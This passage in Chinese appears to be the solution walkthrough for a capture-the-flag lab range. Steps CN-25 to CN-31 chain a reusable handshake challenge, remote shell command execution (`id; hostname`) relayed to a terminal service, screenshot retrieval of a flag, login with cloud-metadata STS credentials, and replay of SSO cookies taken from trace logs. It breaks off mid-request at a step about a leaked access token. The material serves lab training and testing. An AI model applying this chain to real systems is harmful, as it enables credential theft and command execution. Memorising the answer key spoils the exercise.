- **请求**：先 `P(GET,http://n11-agentctl.app.svc:8086/agent/api/v1/handshake)` 得 challenge；再以
  `P(GET,.../agent/api/v1/terminals)` 带 `X-Agent-Token`、`X-Agent-Challenge`、
  `X-Agent-Response` 三个 CN-24 输出。
- **材料/校验**：handshake 只验内部来源，生成 `secrets.token_hex(16)` 并存
  `CHALLENGES[challenge]=now+300`。terminals 的 `_token_ok()` 顺序为 token 常量比较→challenge 存在
  且未过期→SHA-256 response 常量比较。
- **状态/产物**：challenge map 新增一项；终端列表返回六终端，无FLAG。challenge 用后**不删除**，
  300 秒内可对 terminals/command/screenshot 重复复用。
- **证据/审计**：无 receipt；绑定是 Agent token + 当前 N11 内存 challenge + response。保存 challenge
  签发时间、expiresIn 和终端清单。
- **负例/恢复**：任一三项错误均 401 `X-Agent-Token required`；过期后重新 handshake 并重算 response。
  只有 token、只有 response 或沿用另一个 challenge 都不能通过。
- **源码**：`services/n11-agentctl/app.py:67-88,98-118`（`_token_ok/do_GET`）。

### CN-26 N11 代理到 N12 的真实 command

- **请求**：N03 `P(POST,http://n11-agentctl.app.svc:8086/agent/api/v1/terminals/term-fin-03/command)`，
  三 Agent headers 同 CN-25，JSON `{"cmd":"id; hostname"}`。
- **材料/校验**：N11 先验内部来源、terminal ID、完整 CN1；`_proxy_terminal()` 再向 N12
  `/terminal/term-fin-03/command` 转发。N12 独立检查来源、terminal ID 和 `X-Agent-Token`，然后真实
  `subprocess.run(["sh","-c",cmd])`，20 秒超时。
- **状态/产物**：无持久完成位；响应含 terminal/cmd/exitCode/stdout+stderr。challenge/response 不到
  N12 作为替代认证，N12 只重新验证 token。
- **证据/审计**：N11→N12 的关键绑定是同一 Agent token；审计同时保存 N11 请求路径与 N12 exitCode/
  output，证明不是 mock 终端列表。
- **负例/恢复**：未知 terminal 在 N11/N12 均 404；错 token 在 N12 为 401；命令超时返回 output
  `[timeout]`。修正 terminal 或重新执行 CN-25/CN-24，不把 update accepted 当 command 成功。
- **源码**：`services/n11-agentctl/app.py:121-137`（`do_POST`）；
  `services/n12-terminal/app.py:79-95,114-138`（`_auth/do_POST`）。

### CN-27 N11→N12 screenshot 形成 FLAG2 证据

- **请求**：N03 `P(GET,http://n11-agentctl.app.svc:8086/agent/api/v1/terminals/term-fin-03/screenshot)`，
  三 Agent headers 同前。
- **材料/校验**：N11 验 terminal 和完整 CN1，N12 再验 token；只有 action=screenshot 返回该终端
  PNG、Base64 image、尺寸和 `ocrText`。FLAG2 只绑定 `term-fin-03`，其他终端截图不替代。
- **状态/产物**：无写状态；客户端将 image Base64 解码为 PNG，并保存 ocrText、terminal ID、尺寸。
- **证据/审计**：无 receipt；FLAG2 是 N12 文件/屏幕产物，不是 N11 receipt。审计记录 terminal→PNG
  SHA-256→ocrText 的对应关系，本文不转录答案。
- **负例/恢复**：其他 terminal 可返回不同屏幕但不是目标证据；未知 ID 404、错认证 401。重新执行
  CN-25/26 认证后读取正确终端，OCR 字段缺失时检查是否取错 action。
- **源码**：`services/n11-agentctl/app.py:105-118`（terminal proxy）；
  `services/n12-terminal/app.py:86-112`（`do_GET` screenshot）；
  `services/common/cnconst.py:326-333`（`TERMINALS`）。

### CN-28 FLAG2 全链负例回置与可重跑恢复

- **请求**：按审计需要重复 CN-22 的 support/缺证负例、CN-23 的坏 Kafka receipt、CN-25 的旧 challenge，
  最后用有效材料重放 CN-23、CN-25、CN-27；每一步只替换一个变量。
- **材料/校验**：确认错误分别落在 admin、header 存在性、实时 Nacos、Kafka、CN1，而非统一当成“权限
  不足”。N09 receipt 可重放，N11 challenge 在 300 秒内也可重放；N10 session 7200 秒过期需重登。
- **状态/产物**：负例不写状态；成功重放只新增 N06 无状态读取、N09 新 jti（若重签）和 N11 新
  challenge，N12 不设置全局完成位。
- **证据/审计**：审计包应包含每类负例的 HTTP code/error、恢复请求和最终 ELF/PNG 摘要；没有“FLAG2
  完成 receipt”签给 N27。
- **负例/恢复**：N10 进程重启丢 session、N11 重启丢 challenge 是不同故障；分别重登/重握手，Kafka
  receipt 若仍有效可复用，过期则回 N09。
- **源码**：`services/n10-marketing/app.py:134-184`（session/download）；
  `services/n09-kafka/app.py:131-153`（重签）；`services/n11-agentctl/app.py:67-88`（challenge）。

### 10.6 云 key、vault role-bind 与同会话 Salt（CN-29—CN-39）

### CN-29 IMDS STS 登录 N13，仅得到 ops-viewer

- **请求**：N03 `P(POST,http://n13-console.control.svc:8088/api/v1/login)`，JSON
  `{"[REDACTED_CREDENTIAL]":[REDACTED]
  随后 `GET /api/v1/whoami`，`Authorization: Bearer <CON token>`。
- **材料/校验**：N13 先验内部来源；无 apiKey/SSO 分支后进入 STS 分支，将三字段与
  `sts_creds(STS_ROLE)` 精确比较且 Token 非空，成功创建会话。whoami 重新查同一内存 token。
- **状态/产物**：`SESSIONS` 新增 `token→{user:"sts:"+role,role:"ops-viewer",ts}`；响应声明
  `expiresIn=3600`，但 `_session()` 只查 token 是否存在，不检查 ts/TTL。
- **证据/审计**：无 receipt；STS 只证明临时云角色，N13 将其映射为低权限 ops-viewer，不能读 vault
  或 Salt 配置。
- **负例/恢复**：任一 STS 字段错误为 401；回 N16 重取完整三字段。ops-viewer 访问 N21
  `/conf/salt/eapi` 会 403，需走 GitLab cloud-api+role-bind，而不是反复 STS 登录。
- **源码**：`services/n16-metadata/app.py:130-139`（角色凭据）；
  `services/n13-console/app.py:75-87,218-235`（whoami/STS login）。

### CN-30 可选 SSO 材料实时验证及低权限映射

- **请求**：N03 `P(GET,http://n15-skywalking.control.svc:12800/api/traces)` 选择认证 span，再
  `GET /api/trace?traceId=<id>` 取 SSO cookie、user、User-Agent；然后 N13 `POST /api/v1/login`，
  JSON `{"loginType":"sso","ssoCookie":"<cookie>","userAgent":"<原 UA>"}`。
- **材料/校验**：N15 列表会按存储 TTL 标记并过滤 expired，但直接 `/api/trace` 不再按该标记拒绝；
  N13 要求 cookie+UA，实时调用 N14 `/realms/lab/session/validate`。N14 依次检查 cookie 结构、
  session/user、UA、内部来源和年龄 `<=600` 秒。
- **状态/产物**：N13 新增 `sso:<user>→ops-viewer` 会话；不修改 N14 session。响应的 realm-admin
  不提升为 cloud admin。
- **证据/审计**：无 receipt；N14→N13 的实时绑定是 cookie 中 realm/user/sid + 原 UA + 内部 IP +
  600 秒年龄，N13 只消费 active/user。
- **负例/恢复**：缺 cookie/UA 为 400；UA、来源或年龄不符由 N14 返回 401 reasons，N13 为 401。
  重新获取有效 SSO 会话；即使成功，也只是 CN-35 的权限负例，不替代 cloud-api lane。
- **源码**：`services/n15-skywalking/app.py:124-169`（trace routes）；
  `services/n13-console/app.py:178-217`（SSO login）；
  `services/n14-keycloak/app.py:85-135`（session validate）。

### CN-31 N30 公共项目 job 902 trace 泄 PAT

- **请求**：N03 `P(GET

...(truncated for archive size limit)
